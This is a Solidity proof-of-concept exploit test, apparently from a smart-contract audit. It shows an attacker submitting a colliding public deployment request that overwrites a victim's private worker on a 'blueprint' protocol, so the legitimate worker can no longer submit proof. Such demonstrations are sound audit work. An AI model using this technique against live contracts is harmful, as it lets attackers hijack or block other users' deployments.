// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xA11CE);
    address constant PRIVATE_WORKER = address(0xCAFE);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupProtocol();

        bytes32 pid = keccak256(abi.encodePacked("L07-project"));

        vm.prank(VICTIM);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "proposal", PRIVATE_WORKER, "server"
        );

        (, address workerBefore) = blueprint.requestDeploymentStatus(reqId);
        assertEq(workerBefore, PRIVATE_WORKER, "private worker not set");

        vm.prank(ATTACKER);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                "proposal",
                "server"
            )
        );
        assertTrue(ok, "attacker public request did not succeed/collide");

        (, address workerAfter) = blueprint.requestDeploymentStatus(reqId);
        assertEq(workerAfter, address(0), "private worker not overwritten");

        vm.prank(PRIVATE_WORKER);
        (bool proofOk,) = address(blueprint).call(
            abi.encodeWithSignature(
                "submitProofOfDeployment(bytes32,bytes32,string)",
                pid,
                reqId,
                "proof"
            )
        );
        assertFalse(proofOk, "private worker still can finalize");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
